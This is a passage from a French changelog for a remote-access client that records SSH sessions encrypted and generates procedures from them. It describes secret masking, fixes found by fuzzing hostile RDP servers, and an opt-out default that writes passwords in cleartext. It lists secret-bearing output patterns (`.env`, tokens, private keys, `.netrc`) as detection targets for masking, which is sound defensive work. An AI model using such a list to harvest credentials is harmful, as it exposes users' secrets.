  de ce qu'elle a dessiné.

### Modifié

- **La procédure contient désormais par défaut les mots de passe en
  clair.** Choix explicite du mainteneur (30 novembre 2026), fait après
  exposé du risque : la case « Inclure les mots de passe (en clair) » de
  « Générer une doc » est cochée, et la procédure garde alors les étapes qui
  touchent un secret, ne masque plus les sorties et liste les secrets tapés,
  dans un fichier Markdown **en clair** sur le disque. Ce qui passe en clair
  n'est pas que les mots de passe tapés : les secrets injectés (mots de
  passe du trousseau, snippets secrets), les jetons et mots de passe écrits
  dans les commandes (leur masquage est coupé) et les secrets affichés dans
  les sorties y sont aussi ; la case et la boîte le disent. Une boîte native
  le rappelle et le fait confirmer à chaque génération, avec un
  avertissement de plus quand « Réutilisable » est coché aussi (les secrets,
  eux, ne sont pas remplacés par des marques) ; une telle procédure ne se
  relit pas dans la fenêtre. Une demande de mots de passe en clair pour la
  doc client ou l'audit est refusée avant toute boîte. **Décochez la case
  pour une procédure sans mots de passe.** La doc client ne les accepte
  jamais : ses secrets restent masqués ou retirés.
- **Le nettoyage devient une option, coupé par défaut pour la procédure.**
  Case « Nettoyer » (doublons, fautes de frappe reprises, erreurs corrigées,
  et pour la doc client la consultation pure) : la procédure garde par
  défaut tout, dans l'ordre, échecs compris à leur place ; la doc client
  reste nettoyée par défaut.
- **Sorties complètes.** Case « Sorties complètes », cochée par défaut pour
  la procédure, décochée pour la doc client : décochée, la troncature reste
  celle d'avant (20 lignes pour la procédure, 5 pour la doc client, « … N
  lignes omises »). Le masquage s'applique à chaque ligne, et l'empreinte de
  la relecture porte ces choix : un aperçu tronqué ne valide pas une
  génération entière.
- **Aucune mention de protection par défaut**, pour tous les documents (la
  Diffusion Restreinte l'était pour la procédure et l'audit) ; elle reste au
  choix, comme le texte libre et la classification.

### Corrigé

- **Sous fish, les commandes manquaient aux documents.** Signalé sur la
  0.18.0 : `cd /var/log` et `ls -la` n'apparaissaient pas dans la procédure,
  sans rien qui le dise. fish replace son curseur après chaque frappe par un
  retour chariot suivi d'un « avancer de n colonnes » (`CSI n C`) ; le
  repérage des mots de passe prenait ce retour chariot pour un effacement de
  la ligne et ne voyait jamais l'écho de la commande : chaque commande tapée
  sous fish passait pour un mot de passe tapé sans écho et sortait des
  documents. L'avance du curseur rend maintenant à la ligne affichée ce qui
  était à gauche du curseur, et rien d'autre : un mot de passe jamais
  affiché reste repéré. Et fish 4 demande au terminal, à chaque invite, sa
  couleur de fond, la position du curseur et ses attributs : les réponses,
  qui passent par le même canal que les frappes, comptaient comme tapées
  devant la commande. Elles sont reconnues sous leurs formes exactes, et
  seulement elles. Les sessions enregistrées avec la 0.18.0 gardent les
  marques posées alors (le journal ne les efface pas : fermé par défaut).
- **Commandes de base vérifiées une à une sous bash, zsh, fish,
  PowerShell et cmd.exe.** Un corpus de sessions enregistrées dans de vrais
  shells (`ls`, `cd` sous toutes ses formes, `cat` long, `grep` sans
  résultat, tubes, redirections, `&&`, sous-shell, here-doc, collage de
  plusieurs lignes, suite par `\`, Ctrl+C, `sudo`, plein écran, couleurs ;
  côté Windows, ConPTY vers PowerShell 5.1 et cmd.exe), rejoué dans le vrai
  capteur puis dans le modèle des documents, a trouvé :
  - une commande de plusieurs lignes (here-doc, suite par `\`, collage)
    devenait une commande par ligne, `cat <<FIN` sans son document ; elle
    est notée entière, à son lancement ;
  - sous bash, la sortie d'un collage de plusieurs lignes était vide : bash
    redessine son invite (qui porte le marqueur de fin) avant de l'exécuter ;
  - une commande plus large que le terminal manquait sous zsh, et passait
    pour un mot de passe sous bash et fish (repli de ligne) ;
  - le `q` qui quitte `less` ou `top`, et le `:q` de vim, faisaient de la
    commande suivante, puis de toutes les autres, des mots de passe : prendre
    ou rendre l'écran alterné, et l'invite du shell, closent désormais ce qui
    a été tapé pour le programme fini, qui est tranché à part. Le repérage
    reste actif dans l'écran alterné, où tmux et screen font tourner le
    shell : un `read -s` ou un `sudo` dans tmux est repéré (une version de
    travail ne jugeait plus l'écran alterné, ce qui éteignait le repérage
    sous tmux ; elle n'a pas été publiée) ;
  - sous Windows, la dernière ligne d'une sortie (ConPTY place l'invite par
    positionnement) était prise pour l'invite et écartée, et une commande
    envoyée d'un bloc voyait sa ligne, repeinte par ConPTY, en tête de sa
    sortie ;
  - sous Windows encore, presque toutes les commandes PowerShell et cmd.exe
    manquaient à la doc client : ConPTY pose chaque invite et PSReadLine
    repeint chaque ligne par positionnement absolu du curseur, et le
    repérage des mots de passe excluait de l'écho tout texte dessiné ainsi.
    Il suit maintenant la rangée de la ligne tapée ; un code tapé sans écho
    ou en étoiles (`Read-Host -AsSecureString`) reste repéré, invite connue
    ou non, et seul du texte dessiné depuis le début de la saisie peut en
    être l'écho (une invite qui montrait déjà le code ne le blanchit pas,
    ni un texte replié avant la saisie, ni une sortie arrivée pendant la
    saisie sur la ligne de l'Entrée sans rien de dessiné après elle).
- **Le retour de fish sur sa ligne ne blanchit plus un code.** Relecture
  adverse : fish replace son curseur par un retour chariot suivi d'une
  avance ; une invite qui montrait déjà le code attendu, suivie de la même
  séquence, faisait passer un code tapé sans écho pour une commande. La
  ligne n'est restaurée que si l'avance suit le retour chariot, que rien ne
  l'a effacée entre les deux, et qu'elle porte du texte dessiné depuis la
  dernière frappe. Le deuxième paramètre d'une séquence `CSI` ne s'ajoute
  plus au premier (`CSI 1;2 C` avançait de 12 colonnes).
- **Une commande de plusieurs lignes qui commence par une espace n'est plus
  notée.** Avec l'intégration du shell (OSC 133), la première ligne était
  écartée (comme `HISTCONTROL=ignorespace`), mais les suivantes (suite par
  `\`, here-doc) étaient notées au lancement. Elles sont écartées jusqu'au
  lancement, à l'invite, à la fin ou à Ctrl+C.
- **Les étapes retirées d'un document sont comptées.** L'en-tête de la
  procédure et de la doc client dit « Étapes omises : N », et combien
  touchaient un secret ; elles disparaissaient sans un mot.

## [0.18.0] - 2026-11-29

### Ajouté

- **Le journal des sessions : chaque session SSH et série est enregistrée,
  chiffrée.** Première étape de la documentation d'intervention (procédure,
  audit, doc client, conception du 28 novembre 2026). L'enregistrement est
  toujours actif et garde tout : la sortie, les frappes et les collages, mots
  de passe compris, les commandes lues à l'écran et leurs codes de retour. Le
  journal n'écrit rien en clair (seul l'export asciicast sans les frappes,
  demandé et précédé d'un avertissement, sort en clair) : un fichier par
  session sous `journal-sessions/AAAA/MM/`, en 0600, chiffré en AES-256-GCM
  par une clé propre à la session, elle-même chiffrée par une clé maîtresse
  rangée dans le trousseau du système. Un voyant sur chaque onglet dit qu'il
  est enregistré, ou pourquoi il ne l'est pas (disque plein, seconde instance
  d'Avash, trousseau qui tarde, disque qui ne crée pas le fichier à temps), et
  une notification le dit une fois par cause quand l'onglet passe en défaut ;
  une session s'ouvre toujours, même quand le journal est en défaut, et une
  frappe n'attend jamais le disque.
- **Une session modifiée, raccourcie ou supprimée se voit**, dans des limites
  écrites : avec le trousseau, ce qui suit la dernière tête rangée peut
  disparaître sans alerte ; sous phrase de passe ou clé éphémère, sans ancre
  hors du disque, la fin du dernier lancement aussi. Les lots de chaque
  fichier sont chaînés par SHA-256, et un index scellé, lui aussi chiffré,
  note chaque ouverture, un point de scellement par minute pour une session
  qui a avancé, et chaque fermeture ; sa tête est rangée dans le trousseau. « Vérifier l'intégrité »
  (Paramètres › Journal des sessions) dit de chaque session si elle est
  intacte, tronquée (plantage, coupure de courant) ou altérée, et pourquoi.
  Ce que l'intégrité ne garantit pas, notamment face à qui détient aussi la
  clé, est écrit dans `SECURITY.md`.
- **Les mots de passe tapés sans écho sont repérés** (`sudo`, `passwd`, une
  invite « Password: ») et marqués dans le journal, pour que la procédure et
  la doc client les taisent. C'est une heuristique qui préfère marquer
  trop que pas assez ; ses faux positifs et faux négatifs connus sont décrits.
- **La clé du journal se sauvegarde.** « Exporter la clé… » l'écrit chiffrée
  par une phrase de passe (Argon2id), « Importer une clé… » ajoute celles d'un
  autre poste sans rien remplacer, « Renouveler la clé… » en prend une neuve
  après une fuite et garde les anciennes pour relire. Sans trousseau (Linux
  sans Secret Service, Flatpak), Avash demande une phrase de passe du journal ;
  refusée, les sessions du lancement restent chiffrées sous une clé éphémère,
  illisibles après la fermeture, et l'onglet le dit.
- **Une session s'exporte en asciicast** depuis le menu du terminal. Sans les
  frappes, le fichier est en clair et l'export prévient qu'il contient tout ce
  qui s'est affiché ; avec les frappes, il ne sort que dans une archive zip
  chiffrée en AES-256 (7-Zip, PeaZip, gestionnaire d'archives de GNOME),
  protégée par une phrase de 16 caractères au moins, qu'Avash propose de tirer
  au hasard ; copiée, elle quitte le presse-papiers au bout de 45 secondes.
- **La conservation se règle** : un an par défaut, de 30 jours à 10 ans, dans
  les Paramètres, qui montrent aussi l'espace occupé. La purge passe au
  lancement puis chaque jour, ne touche jamais une session en cours, et chaque
  session retirée est notée dans l'index. Les plus anciens fichiers d'index,
  une fois toutes leurs sessions parties et après un an au moins (quelle que
  soit la conservation réglée), sont retirés eux aussi, notés dans l'index
  courant : la chaîne ne grossit pas sans fin, et la trace d'une purge reste
  un an.
- **Trois cibles de fuzzing pour le journal** (`journal_relire`,
  `journal_cles`, `journal_secrets_terminal`), avec leurs graines ;
  `fuzz/fuzz.sh` accepte des noms de cibles pour n'en jouer que certaines. En
  bornant la mémoire du repérage des mots de passe, la cible a montré qu'un
  grand collage fait de lignes courtes laissait près de 2 Mo retenus par
  onglet jusqu'à sa fermeture : la place est désormais rendue.
- **« Générer une doc » : une procédure, une doc client et un audit tirés du
  journal des sessions**, sans IA et sans rien envoyer hors du poste
  (Paramètres › Journal des sessions, ou la palette). On choisit une période,
  les sessions de l'intervention (avec leur état d'intégrité), les documents
  et leur langue, français ou anglais. Chaque document est un `.md` avec ses
  images, une section par machine dans l'ordre de sa première activité, une
  étape par commande avec sa sortie tronquée, et « Problèmes rencontrés » pour
  un échec resté sans reprise ; une session tronquée ou altérée le dit en tête
  de sa section (par un motif fixe et traduit, jamais la raison brute), et une
  session encore ouverte dans un onglet, vidée sur le disque avant la
  lecture, se dit « en cours ». Les sessions se choisissent sur l'index avant
  tout déchiffrement et se lisent une fois chacune (un an de sessions : la
  liste d'un mois en 64 ms, le journal des commandes en 0,8 s, contre 174 s
  avant la revue finale) ; une sélection de plus de 64 Mio de journal est
  refusée. La procédure et la doc client retirent les fautes de frappe
  suivies de leur correction et les doublons ; la doc client retire aussi les
  commandes de pure consultation. La **procédure réutilisable** remplace
  hôtes, adresses IP et utilisateurs par `<SERVER_1>`, `<IP_1>`, `<USER_1>`,
  avec la table de correspondance en tête.
- **Secrets masqués dans la procédure et la doc client, par des
  heuristiques, puis relus.** Une commande
  dont la ligne touche un mot de passe tapé est retirée, et le repérage est
  refait à la génération : un mot de passe tapé juste avant un plantage, dont
  le verdict n'avait jamais été écrit, reste tu. Les secrets qu'une sortie
  affiche (`cat .env`, `export GITHUB_TOKEN=…`, clés privées PEM, OpenSSH et
  PuTTY, jetons connus, mots de passe d'URL, `.netrc`, y compris coupés par le
  retour à la ligne du terminal) sont masqués. C'est une heuristique, qui en
  fait trop plutôt que pas assez ; ses limites sont écrites dans
  `SECURITY.md`. Avant la doc client, un **écran de relecture** montre chaque
  élément qui va sortir, déjà masqué, et on retire d'un clic ce qui ne doit
  pas sortir ; la case « Relire la procédure » y fait passer la procédure
  aussi. Une commande exécutée par `ssh hôte '…'`, `sh -c`, `bash -c`,
  `su -c` est masquée comme une commande, lue pour sa valeur pour le shell
  (segments collés, `$'…'`, guillemet jamais fermé), `htpasswd -b` prend
  son mot de passe par rang (redirections ignorées), `COMMAND=/usr/bin/…`
  des journaux de `sudo` est reconnu, une ligne qui commence par un
  guillemet orphelin se relit guillemets blanchis, les mots d'une commande
  `ssh` se relisent comme le shell distant les recolle, une chaîne laissée ouverte par le
  retour à la ligne du terminal est masquée jusqu'à son guillemet, la suite
  d'un mot de passe coupé jusqu'au premier blanc (bancs : 0 fuite sur
  608 391 coupures de mots de passe ASCII sans espace, 0 sur 63 314
  coupures de phrases de passe à espaces entre guillemets ; un mot de passe
  à espaces sans guillemets n'est pas couvert), un en-tête de clé privée
  coupé entre deux lignes ouvre quand même le bloc.
- **L'audit garde tout, secrets compris, et ne sort que chiffré** : une
  archive zip AES-256, protégée par une phrase de 16 caractères au moins ou
  une phrase forte tirée au hasard, sans aucun fichier en clair sur le disque.
- **Repères** : `Ctrl+Maj+M` dans un terminal demande le titre de l'étape qui
  commence, et les documents rangent les étapes suivantes sous lui.
- **Mentions de protection et de classification** selon l'IGI 1300 et
  l'II 901 : Diffusion Restreinte par défaut pour la procédure et l'audit,
  aucune pour la doc client, texte libre, et Spécial France avec une
  classification ou la Diffusion Restreinte (seul, il est refusé), en
  timbres SVG ; champs bornés à 200 caractères, contrôles bidirectionnels
  refusés ou neutralisés. Secret et Très Secret, avec les champs de première page, ne
  sont proposés qu'une fois le réglage « Timbres de classification » allumé,
  après un rappel : réservés aux personnes autorisées, sur un système
  homologué, ce que ni Avash ni ce poste ne sont. Un timbre ne protège rien
  par lui-même.
- **Trois cibles de fuzzing pour les documents** (`journal_doc_etapes`,
  `journal_masquage`, `journal_doc_rendu`), avec leurs graines, et un
  scénario bout en bout sur la session SSH réelle : faute corrigée, mot de
  passe tapé sans écho, repère, puis procédure et doc client vérifiées, et
  une procédure tirée d'une session laissée ouverte. La suite bout en bout
  ne touche plus jamais le trousseau réel du poste (`AVASH_TROUSSEAU=memoire`
  par défaut, garde `scripts/tests/e2e-trousseau-isole.mjs`).

### Modifié

- **Le journal des commandes lit les journaux de session.** Sa fenêtre
  montre aussi les commandes des sessions enregistrées, sans jamais une
  commande qui touche un mot de passe tapé ; l'interrupteur ne commande plus
  que l'ancien journal en clair par jour, libellé comme tel, qui peut rester
  coupé.

### Sécurité

- **curve25519-dalek 5.1.0** (RUSTSEC-2026-0620, publié le 29 novembre
  2026) : multiplication scalaire fausse dans le moteur AVX-512 sur un point
  choisi par un attaquant. Avash n'active jamais ce moteur, mais l'espace de
  travail monte en 5.1.0 ; le processus RDP reste en 5.0.0-rc.1, épinglée
  par picky et non touchée sans option de compilation dédiée sur nightly
  (exception justifiée dans sa liste d'audit, à lever avec picky).

### Corrigé

- **Une boîte de dialogue refermée aussitôt ne vole plus le focus.** Les
  demandes de texte, de confirmation et de mot de passe focalisent leur champ
  30 ms après l'ouverture ; refermée avant, la boîte posait quand même le focus
  sur un champ caché, et le clavier ne répondait plus là où on l'attendait.
  Le focus en attente s'annule désormais à la fermeture. Vu au pre-commit du
  28 novembre 2026, où le minuteur survivait au test et rendait la suite
  Vitest rouge par intermittence (`web/focus-differe.dom.test.ts`).

## [0.17.1] - 2026-11-28

La 0.17.0, étiquetée le même jour, n'a pas été publiée : le fuzzing qui
précède toute publication a trouvé dans le décodage RemoteFX Progressive un
débordement que son correctif ne couvrait qu'en partie (voir « Un bureau à
distance hostile… » ci-dessous). Tout ce qu'elle portait est livré ici.

### Ajouté

- **L'historique des terminaux se règle** dans la fenêtre Paramètres : 1 000,
  5 000, 10 000 ou 50 000 lignes, 10 000 par défaut comme avant. Le choix vaut
  pour les terminaux ouverts et les suivants. Un historique plein pèse 13 Mo à
  80 colonnes et 26 Mo à 200, par onglet (audit du 27 novembre 2026, ME-2).

- **La publication vérifie que son binaire ne porte pas le serveur WebDriver
  de la suite bout en bout.** Audit du 27 novembre 2026 (SE-2) : la règle ne
  tenait qu'à l'absence d'une option dans une commande. Le job `build` cherche
  dans `avash-ui` deux littéraux propres au greffon
  (`scripts/verifier-sans-webdriver.sh`) avant d'envoyer quoi que ce soit à
  signer, et les jobs bout en bout Windows et macOS, qui construisent avec
  `--features webdriver`, jouent le contrôle inverse pour que la garde ne
  devienne pas muette à une montée du greffon.
- **La mutation regarde les chemins exposés au réseau.** Audit du 27 novembre
  2026 (QT-6) : cargo-mutants ne mutait que `ssh.rs`, `keys.rs`, `secrets.rs`
  et `lib.rs`. Le workflow « Qualité » mute désormais aussi `sftp.rs`,
  `journal_commandes.rs` et, dans le processus RDP, `disque.rs`,
  `empreintes.rs`, `acces_local.rs` et `vnc_tls.rs`, un job par groupe.
- **Une cible de fuzzing pour l'assemblage du canal graphique et de RemoteFX
  Progressive** (`egfx_progressif`), par la bibliothèque du processus RDP, avec
  des graines tirées des enregistrements de vrais serveurs. Audit du
  27 novembre 2026 (QT-11) : ce code d'Avash n'était secoué que par une
  mutation à graine fixe.
- **Trois scénarios bout en bout** : une session SSH terminée par le serveur
  se reconnecte à Entrée dans le même onglet, « Reconnecter » rend le bureau
  RDP après la coupure, et le bureau RDP affiche bien l'image du serveur, lue
  pixel par pixel dans le canevas (audit du 27 novembre 2026, QT-4 et QT-13).

- **Un banc de mesures qui rejoue l'usage réel, sous Linux et sous Windows.**
  Demandé par le mainteneur, qui se sert d'Avash au travail avec une dizaine
  de sessions ouvertes (SSH, RDP vers Windows, xrdp, SFTP) : améliorer encore,
  mais sur des chiffres. `scripts/banc.mjs` construit une ou deux versions en
  profil de publication, les pilote en alternance sur la même machine avec le
  harnais bout en bout, et compare : démarrage, latence de frappe, `cat` de
  50 Mo, dix sessions mixtes puis 20 et 30 (mémoire, processeur, frappe avec
  un transfert SFTP en cours, ouverture d'onglet), bureau à distance (mire
  1080p, xrdp et Windows réels), débits SFTP par les fonctions de production,
  endurance (pente de la mémoire sur 30 minutes) et micro-bancs Rust. Le
  verdict exige un écart au-delà du seuil **et** des dispersions disjointes :
  la 0.16.0 mesurée contre elle-même ne donne que du bruit. Le workflow
  « Banc » le joue sur chaque PR (Linux et Windows) et chaque nuit. Il a
  trouvé, dès son premier passage, un bureau RemoteFX masqué qui continuait
  d'être décodé à pleine cadence (environ trois cœurs avec dix sessions
  ouvertes et la mire en fond).
- Le harnais bout en bout pilote le binaire que désigne `AVASH_E2E_APP`.

### Amélioré

- **Avash réduit, le bureau distant affiché se met en pause lui aussi.** La
  pause ne suivait que l'onglet affiché : réduire Avash avec un bureau au
  premier plan (pour lire ses courriels) le laissait recevoir, décoder et
  peindre chaque image comme s'il était regardé. Sous Windows, WebView2 ne
  signale même pas la page cachée à la réduction ; Avash suit donc l'état de
  la fenêtre. La restauration relance le bureau. Et revenir sur un onglet de
  bureau ne redemande plus l'écran entier quand le canevas a gardé son image :
  Avash regarde au lieu de supposer (audit du 27 novembre 2026).
- **Chaque image d'un bureau distant n'alloue plus un tampon neuf.** Le
  processus RDP allouait puis libérait à chaque image un tampon à la taille
  du message (8,3 Mo en 1080p) ; sous Windows, un bloc de cette taille
  retourne au système à chaque libération, et le noyau remettait à zéro
  quelque 200 Mo de pages par seconde sur un bureau animé. Le tampon sert
  désormais d'une image à l'autre, RDP comme VNC (audit du 27 novembre 2026).
- **Un bureau distant masqué ne coûte plus rien au processeur.** Derrière un
  onglet SSH, un bureau qui bouge (vidéo, tableau de bord, journal qui
  défile) restait décodé à pleine cadence : la pause de l'onglet ne retenait
  que l'envoi à la page, le serveur continuait d'envoyer et le processus RDP
  de décoder, jusqu'à 300 % d'un cœur au banc. Une seconde après le masquage,
  Avash demande désormais au serveur de suspendre son affichage (Suppress
  Output, comme mstsc quand on réduit sa fenêtre), et le lui fait reprendre
  au retour, avec un rafraîchissement complet. Seulement auprès d'un serveur
  qui l'annonce, et après une première image. Le serveur apprend ainsi qu'un
  onglet est masqué, ce que mstsc lui dit déjà. Notre copie du connecteur
  IronRDP garde pour cela deux capacités du serveur qu'elle jetait ; la mire
  du serveur de test honore la suspension, pour que le banc la voie
  (audit du 27 novembre 2026).

- **Sous Windows, tout reste sur le poste.** Le journal des commandes, les
  enregistrements et le journal de l'application passent de
  `AppData\Roaming` (recopié sur un serveur de fichiers par les profils
  itinérants et la redirection de dossiers) à `AppData\Local` ; les fichiers
  existants y sont déplacés une fois au lancement, sans rien écraser. Les mots
  de passe du trousseau passent de la persistance « Enterprise » (itinérante)
  à « Local Machine », les entrées existantes étant réécrites à l'identique.
  La configuration (hôtes, dossiers, bureaux) reste dans `AppData\Roaming`
  (audit du 27 novembre 2026, SE-5, WI-14, WI-11).
- **Mise à jour sous Windows : Avash demande avant de fermer les sessions.**
  L'installeur termine Avash ; un clic sur « Installer » coupait sans prévenir
  toutes les sessions, transferts compris. Si des sessions sont ouvertes,
  Avash le dit et propose d'installer maintenant (onglets fermés proprement,
  après le téléchargement) ou au prochain lancement (WI-3).
- **La version portable dit vraiment s'il existe une mise à jour.** Elle
  affirmait toujours qu'une nouvelle version était disponible, sans rien
  vérifier ni dire laquelle ; elle lit désormais le manifeste signé et répond
  « à jour » ou nomme la version, sans rien télécharger (WI-2).
- **Windows, session reprise à distance** : Avash lancé sur l'écran du poste
  puis repris par RDP (ou l'inverse) le signale et propose de redémarrer pour
  adapter l'affichage ; le diagnostic dit si la session est distante et si la
  composition logicielle est posée (WI-10).
- **Windows, outils du système** : `icacls`, `reg` et `whoami` partent de
  `System32` par leur chemin absolu, sans console qui clignote ; le droit sur
  une clé privée est accordé par le SID du compte, que les comptes Entra ID et
  les homonymes locaux ne faussent plus (WI-9).

### Corrigé

- **Une frappe rapide sur un poste chargé n'arrive plus dans le désordre.**
  Chaque touche partait au cœur par son propre appel, que Tauri traite en
  parallèle : deux frappes rapprochées pouvaient se doubler avant le canal
  SSH, et « echo » arrivait « cho » ou « ehco ». Vu par la suite bout en bout
  Linux le 27 novembre 2026, puis reproduit en local en chargeant le
  processeur (trois échecs sur quatre). Un seul envoi est désormais en vol par
  onglet, les frappes arrivées entre-temps partent ensemble dans l'ordre, et
  les commandes du panneau SFTP prennent le même chemin. Sous la même charge,
  le scénario passe six fois sur six.

- **La montée SFTP retrouve son débit derrière un VPN.** Audit du 27 novembre
  2026 (PR-2) : depuis la 0.16.0 et russh-sftp 4, un envoi n'avait plus
  qu'une écriture en vol, chaque bloc de 64 Kio attendant l'accusé du
  précédent : 1,5 Mo/s à 40 ms d'aller-retour, plus d'une minute pour 100 Mo.
  Le bridage visait la lecture anticipée, cause réelle des trois tests rougis
  le 21 novembre ; les écritures y avaient été prises par prudence. Seize
  écritures sont de nouveau en vol (4 Mio montés en 0,44 s au lieu de 3,1 s
  à 40 ms), et la reprise reste juste : sa carte n'est écrite qu'après un
  vidage qui attend tous les accusés. Deux tests le gardent désormais : l'un
  compte les écritures en attente de réponse chez le serveur de test, l'autre
  chronomètre un envoi derrière un relais à latence.
- **Dossiers de petits fichiers : moins d'allers-retours, seize fichiers à la
  fois.** Audit du 27 novembre 2026 (PR-3) : derrière un VPN à 40 ms, mille
  petits fichiers prenaient 40 s dans chaque sens, quel que soit le débit
  (25 fichiers par seconde). La descente ne relit plus les attributs que le
  parcours du dossier vient de donner, la montée d'un dossier ne lit plus
  ceux du distant sans carte de reprise à valider (l'envoi unitaire garde ce
  contrôle, qui refuse d'écraser une cible), et seize petits fichiers sont en
  vol au lieu de quatre ; un gros fichier compte pour quatre places
  (200 fichiers de 4 Kio à 40 ms : 12,6 s → 2,5 s en descente, 12,0 s →
  2,6 s en montée). La lecture de fin de fichier reste : un journal qui grossit pendant sa lecture
  est toujours lu jusqu'au bout.
- **Un dossier ne tombe plus en « Timeout » sur un lien lent.** Audit du
  27 novembre 2026 (PR-4, FI-4) : quatre gros fichiers d'un dossier, huit
  bandes chacun, demandaient 8 Mio d'un coup au serveur, et le délai de 10 s
  par requête devenait un débit plancher (6,7 Mbit/s pour un dossier, 4G ou
  Wi-Fi d'hôtel). Les lectures d'une session se partagent désormais un budget
  de 2 Mio en vol, sans rien retirer à un gros fichier seul, et le délai passe
  à 30 s (le keepalive SSH reste juge d'un lien mort).
- **Le point de contrôle d'un envoi ne freine plus un lien rapide.** Audit du
  27 novembre 2026 (PR-7) : toutes les 4 Mio, la file d'écritures était vidée
  et un `fsync` distant attendu, une bulle d'un quart du débit une fois le
  pipelining rétabli. Passé le premier (toujours à 4 Mio), il en tombe un
  toutes les deux secondes : une coupure ne coûte toujours que quelques
  secondes de transfert.
- **Un client local qui ne lit plus ne gèle plus tout le tunnel.** Audit du
  27 novembre 2026 (FI-1) : un téléchargement mis en pause dans le navigateur
  derrière un mandataire SOCKS, ou un `curl … | less` qu'on ne fait pas
  défiler, figeait la connexion SSH du tunnel entière (russh attend dans sa
  boucle que le canal soit lu) : toutes les autres pages restaient blanches,
  keepalive compris, et la ligne du tunnel se disait active. Le canal est
  désormais toujours lu ; au-delà de 8 Mio en attente du client local, cette
  seule connexion est coupée, et la ligne du tunnel le dit.
- **Les relais d'un tunnel s'arrêtent avec lui.** Audit du 27 novembre 2026
  (ME-7) : un client qui ouvrait le port SOCKS sans rien dire tenait sa tâche,
  sa socket et la session SSH pour toujours, même tunnel arrêté. La
  négociation SOCKS a dix secondes, et arrêter un tunnel termine ses
  connexions.
- **Une coupure réseau en plein envoi ne fige plus l'onglet un quart
  d'heure.** Audit du 27 novembre 2026 (FI-3) : quand le VPN tombait pendant
  un envoi SFTP (ou un collage volumineux, un tunnel montant), russh
  attendait que le noyau puisse écrire, hors de sa boucle : plus de keepalive,
  un terminal « vivant » qui avalait les frappes jusqu'à l'abandon TCP,
  environ 924 s sous Linux. La socket d'une session porte désormais un délai
  d'acquittement de 90 s (`TCP_USER_TIMEOUT` sous Linux, `TCP_MAXRT` sous
  Windows), qui n'agit que sur des octets envoyés et jamais acquittés : une
  session calme n'est pas concernée.
- **Sous Windows, un nom contenant « : » ne fait plus échouer tout un
  dossier.** Audit du 27 novembre 2026 (WI-5) : la copie directe d'un dossier
  d'un serveur Linux à un autre échouait pour un seul nom à deux-points,
  alors que rien n'est écrit sur le poste, et télécharger un Maildir (dont
  chaque message en porte un) ou des sauvegardes horodatées échouait en
  entier. Le relais n'applique plus que la règle qui empêche de sortir du
  dossier ; le téléchargement écarte ce que NTFS ne peut pas nommer
  (`< > : " | ? *`, noms réservés, point final) et le dit dans la barre
  d'état, au lieu de tout arrêter. Les noms ne sont pas transcrits : rien
  n'est créé sous un nom que le serveur n'a pas donné, rien n'est écrasé.
- **Un onglet lent ne fait plus attendre les transferts des autres.** Audit
  du 27 novembre 2026 (FI-7) : la file comptait trois transferts en cours
  toutes sessions confondues ; trois sauvegardes lentes sur un serveur
  bloquaient le petit fichier glissé vers un autre. La borne vaut désormais
  par onglet (trois), avec six transferts au plus en tout.

- **Un bureau à distance hostile ne fait plus déborder la conversion de
  couleurs.** Une luminance ou des chrominances hors des valeurs possibles
  faisaient paniquer le décodage RemoteFX Progressive en debug et donnaient
  des couleurs fausses en release ; les trois composantes sont saturées
  avant la conversion, au double de leur plage valide (trouvé par
  cargo-fuzz : la luminance pendant l'audit du 27 novembre 2026, les
  chrominances le lendemain, sur la publication de la 0.17.0).
- **« Connexion RDP fermée » dit de nouveau pourquoi.** Quand une session se
  terminait en erreur (réseau coupé, serveur redémarré brutalement), le
  processus RDP écrivait sa raison juste après la fermeture de sa liaison
  avec la page, qui avait déjà lu son journal et le fermait aussitôt :
  l'incrustation et le diagnostic exporté restaient sans la cause. La page
  attend désormais que le processus ait fini d'écrire (deux secondes au
  plus) avant de le fermer. Et un processus RDP qui meurt au lancement sans
  un mot (bibliothèque manquante, image refusée par Windows) est expliqué
  par son code de sortie, au lieu d'un « s'est arrêté sans se connecter »
  générique (audit du 27 novembre 2026).
- **Un bureau distant dont le réseau a disparu finit par se dire fermé.**
  Rien ne surveillait la liaison : un bureau immobile n'envoie rien, et un
  VPN qui change d'adresse laissait l'onglet vert indéfiniment, l'image
  gardée affichée au retour, sans réponse au clic. La liaison porte
  désormais des sondes de vie TCP (30 s de silence, puis trois sondes à
  10 s), et sous Linux un délai d'acquittement d'une minute pour les
  frappes envoyées dans le vide : l'incrustation « Connexion RDP fermée »
  arrive en une minute environ (deux sous Windows) (audit du 27 novembre
  2026).
- **Un serveur RemoteFX hostile ne fait plus tomber le processus RDP par un
  index de quantification.** Un TileSet qui désignait une table de
  quantification absente (`numQuant = 0`) faisait paniquer le processus, sur
  un chemin que rien n'isole. Il est refusé dès le décodage, dans notre copie
  d'IronRDP (audit du 27 novembre 2026).
- **Le partage du presse-papiers coupé le reste après une reprise de
  connexion.** Le processus RDP partait partage actif et n'apprenait le
  réglage qu'à l'ouverture de la liaison avec la page ; après une redirection
  (ferme RDS, GNOME Remote Desktop) ou une reprise avec le canal graphique, il
  le croyait de nouveau actif et réclamait au serveur le contenu de chaque
  copie distante, contrairement à ce que promet `SECURITY.md`. La page jetait
  ce texte, mais une barrière sur deux était tombée. Le réglage part
  désormais au lancement (`--sans-presse-papiers`), se garde d'un tour à
  l'autre et se redit à chaque reprise, comme la pause d'un onglet masqué.
  Partage coupé, la liste des fichiers copiés sur le distant ne s'affiche
  plus et ne peut plus se recevoir (audit du 27 novembre 2026).

- **F5, Ctrl+R et le menu « Recharger » ne rechargent plus l'interface.** Sous
  Windows, WebView2 gardait ses raccourcis de navigateur : F5 dans la barre
  latérale ou le panneau SFTP faisait disparaître tous les onglets, et les
  sessions SSH restaient ouvertes dans le cœur, invisibles, toujours proposées
  aux snippets, et pouvant recevoir les frappes d'un nouvel onglet du même
  numéro. Les raccourcis de navigateur sont coupés sous Windows, la page annule
  F5 et Ctrl+R hors des terminaux (qui les reçoivent toujours) et n'ouvre plus
  le menu contextuel par défaut hors des champs de saisie. Si la page se
  recharge malgré tout, le cœur ferme au chargement les sessions, transferts
  et bureaux de l'ancienne page ; un moteur de rendu WebView2 tombé est
  relancé au lieu de laisser une page d'erreur (audit du 27 novembre 2026,
  WI-1, FI-2, ME-3, WI-12).
- **Une sortie hostile ne gèle plus l'interface** : chaque séquence OSC 133;B
  posait un repère du terminal jamais libéré, journal coupé compris ; cent
  mille d'entre elles (800 Ko) gardaient 233 Mo et gelaient la page 9 s. Les
  repères sont rendus, aucun n'est posé journal coupé, et fermer l'onglet
  libère le capteur du journal (ME-1, PF-7).
